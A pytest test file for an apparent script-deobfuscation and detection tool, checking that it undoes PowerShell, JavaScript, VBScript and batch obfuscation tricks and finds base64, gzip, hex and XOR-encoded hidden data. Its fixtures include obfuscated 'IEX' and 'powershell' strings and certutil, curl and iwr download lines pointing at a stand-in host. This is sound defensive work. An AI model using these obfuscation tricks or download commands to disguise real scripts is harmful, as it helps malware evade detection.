import base64
import gzip
import random
import time
import zlib
from pathlib import Path

import pytest
from deadduck_text import Source

from deadduck.plugins.script.blobs import find
from deadduck.plugins.script.simplify import simplify
from tests.bench import Bench

PS, JS, VBS, BAT = (f"script/{name}" for name in ("powershell", "javascript", "vbscript", "batch"))


@pytest.mark.parametrize(
    ("kind", "script", "expected"),
    [
        (PS, "('Down'+'load' + \"String\")", "'DownloadString'"),
        (PS, "I`nv`oke-Ex`pression", "I`nvoke-Expression"),
        (PS, 'Write-Host "a`nb`tc"', 'Write-Host "a`nb`tc"'),
        (PS, "&(\"{1}{0}\" -f 'X','IE')", "&'IEX'"),
        (PS, "[char]73+[char]0x45+[char]88", "'IEX'"),
        (PS, "([char[]](72,105) -join '')", "'Hi'"),
        (PS, "-join [char[]](72,105)", "'Hi'"),
        (PS, "'IzzEX'.Replace('zz','')", "'IEX'"),
        (PS, "'IzzEX' -replace 'ZZ',''", "'IEX'"),
        (PS, "'a.b' -replace '.','x'", "'a.b' -replace '.','x'"),
        (PS, "-join 'XEI'[-1..-3]", "'IEX'"),
        (
            PS,
            "$a = 'http://x'\n$b = $a + '/y'\nget $b",
            "$a = 'http://x'\n$b = 'http://x/y'\nget 'http://x/y'",
        ),
        (PS, "$a = 'x'\n$a += 'y'\nget $a", "$a = 'x'\n$a += 'y'\nget $a"),
        (JS, r"'\x65\u0076al'", "'eval'"),
        (JS, r"'\x27'", r"'\x27'"),
        (JS, "String.fromCharCode(101,118, 0x61,108)", "'eval'"),
        (JS, "unescape('%65%76al')", "'eval'"),
        (JS, "'lave'.split('').reverse().join('')", "'eval'"),
        (JS, "'e#val'.split('#').join('')", "'eval'"),
        (JS, "var a = 'WScript';\nx(a + '.Shell');", "var a = 'WScript';\nx('WScript.Shell');"),
        (VBS, 'x = Chr(83) & Chr(&H68) & "ell"', 'x = "Shell"'),
        (VBS, 'y StrReverse("llehS")', 'y "Shell"'),
        (VBS, 'y Replace("S--hell","--","")', 'y "Shell"'),
        (BAT, "p^ow^ersh^ell -c x", "powershell -c x"),
        (BAT, 'echo "a^b"', 'echo "a^b"'),
        (BAT, "set a=shell\npower%a% x", "set a=shell\npowershell x"),
        (BAT, 'set "a=XpowerY"\n%a:~1,5%%a:~-1%', 'set "a=XpowerY"\npowerY'),
        (BAT, "set a=pZZower\n%a:zz=%shell", "set a=pZZower\npowershell"),
        (BAT, "echo %PATH%", "echo %PATH%"),
        # A value that contains its own old one must not grow with every pass.
        (BAT, "set P=C:\\a;%P%\necho %P%", "set P=C:\\a;%P%\necho %P%"),
        (BAT, "set a=%TEMP%\\x\nstart %a%", "set a=%TEMP%\\x\nstart %TEMP%\\x"),
    ],
)
def test_tricks_are_undone(kind: str, script: str, expected: str) -> None:
    assert simplify(script, kind) == expected
    assert simplify(expected, kind) == expected


ORDINARY = {
    PS: "param($Name = 'World')\nWrite-Host \"Hello, $Name\"\nGet-ChildItem C:\\ | Sort Length\n",
    JS: "function add(a, b) { return a + b; }\nconsole.log(add(1, 2) + ' items');\n",
    VBS: 'Dim name\r\nname = InputBox("Your name")\r\nMsgBox "Hello " & name\r\n',
    BAT: "@echo off\r\nif exist out rmdir /s /q out\r\nmkdir out\r\necho done > out\\log.txt\r\n",
}


@pytest.mark.parametrize("kind", ORDINARY)
def test_ordinary_scripts_stay_as_they_are(kind: str) -> None:
    assert simplify(ORDINARY[kind], kind) == ORDINARY[kind]
    assert find(ORDINARY[kind]) == []


COMMAND = b"Write-Output 'this was hidden'; Get-Date"


def numbers(data: bytes) -> str:
    return ",".join(map(str, data))


@pytest.mark.parametrize(
    ("script", "encoding", "content"),
    [
        (base64.b64encode(COMMAND).decode(), "base64", COMMAND),
        (
            base64.b64encode(COMMAND.decode().encode("utf-16-le")).decode(),
            "base64",
            COMMAND.decode().encode("utf-16-le"),
        ),
        (base64.b64encode(gzip.compress(COMMAND)).decode(), "base64, gzip", COMMAND),
        (base64.b64encode(zlib.compress(COMMAND)[2:-4]).decode(), "base64, deflate", COMMAND),
        (COMMAND.hex(), "hexadecimal", COMMAND),
        ("$a = @(" + numbers(COMMAND) + ")", "a list of numbers", COMMAND),
        (
            f"$a = {numbers(bytes(b ^ 35 for b in COMMAND))}; $a | % {{ $_ -bxor 35 }}",
            "a list of numbers, XOR 35",
            COMMAND,
        ),
    ],
)
def test_hidden_data_is_found(script: str, encoding: str, content: bytes) -> None:
    [blob] = find(script)
    assert (blob.encoding, blob.kind, blob.content) == (encoding, "text", content)
    assert script[blob.start : blob.end] in script


def test_random_letters_are_not_taken_for_hidden_text() -> None:
    noise = random.Random(5)  # noqa: S311
    for size in range(24, 400, 4):
        assert find(base64.b64encode(noise.randbytes(size)).decode()) == []


@pytest.mark.parametrize(
    "data",
    [
        b"abc iex x",
        b"\xef\xbb\xbfabc iex x",
        "abc iex x".encode("utf-16"),
        "abc iex x".encode("utf-16-le"),
    ],
)
def test_positions_lead_back_to_the_file(data: bytes) -> None:
    source = Source.read(data)
    start = source.text.index("iex")
    place = source.at(start, start + 3)
    begin, length = place["start"], place["length"]
    found = data[begin : begin + length]
    assert found.replace(b"\x00", b"") == b"iex"


@pytest.mark.parametrize("kind", [PS, JS, VBS, BAT])
@pytest.mark.parametrize(
    "text",
    [
        "'" * 100_000,
        "'a'+" * 50_000,
        "(" * 100_000,
        "$a = 'x';" * 20_000,
        "set a=%a%%a%\n" * 2_000,
        "a=" * 50_000,
        "1," * 100_000,
        " " * 200_000,
        "[char]" * 30_000,
    ],
)
def test_hostile_scripts_do_not_stall(kind: str, text: str) -> None:
    started = time.monotonic()
    simplify(text, kind)
    find(text)
    assert time.monotonic() - started < 5


def test_a_key_that_gives_nonsense_is_not_believed() -> None:
    small = ", ".join(str(number % 60) for number in range(200))
    assert not [blob for blob in find(f"x = [{small}]; y = z ^ 32") if "XOR" in blob.encoding]


@pytest.fixture
def script_bench(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Bench:
    return Bench(tmp_path, monkeypatch, "script")


HIDES = "Script text was written in a way that hides its meaning"


@pytest.mark.parametrize(
    ("kind", "script", "claim"),
    [
        # From detect-libc, a library that many Node.js programs use.
        (JS, "const command = 'getconf X || true';\nchild.exec(command, done);", "Starts another"),
        (JS, "var tool = 'WScript.Shell'; run(tool); x.Run('calc');", "Starts another"),
        (PS, "$site = 'https://x.example/a'\niwr $site", "Downloads something"),
        (VBS, 'tool = "notepad.exe"\nshell.Run(tool)', "Starts another"),
        (BAT, "set URL=https://x.example/a\ncurl -o a %URL%", "Downloads something"),
        (BAT, "set TOOL=certutil\n%TOOL% -urlcache -f http://x.example a", "Downloads something"),
    ],
)
def test_naming_a_command_is_not_hiding_it(
    script_bench: Bench, kind: str, script: str, claim: str
) -> None:
    findings = script_bench.run(script.encode(), kind).findings
    [found] = [name for name in findings if name.startswith(claim)]
    assert "hidden" not in found
    assert HIDES not in findings


@pytest.mark.parametrize(
    ("kind", "script"),
    [
        (JS, "// getconf\nvar a = 'get';\nvar b = 'conf x';\nchild.exec(a + b);"),
        (JS, r"var a = '\x67etconf x'; child.exec(a);"),
        (PS, "$a = 'I' + 'E'\n&($a + 'X') x"),
        (PS, "$a = 'eI'.Replace('e','I') + 'EX'; &('{0}ex' -f 'i') x"),
        (BAT, "set a=cert\nset b=util\n%a%%b% -urlcache -f http://x.example a"),
        (BAT, "set a=cert\n%a%util -urlcache -f http://x.example a"),
        (BAT, "rem certutil\nset a=c^ertutil\n%a% -urlcache -f http://x.example a"),
        (BAT, "set a=Xcertutil\n%a:~1% -urlcache -f http://x.example a"),
    ],
)
def test_putting_a_command_together_is_hiding_it(
    script_bench: Bench, kind: str, script: str
) -> None:
    assert script_bench.run(script.encode(), kind).findings[HIDES] == "medium"
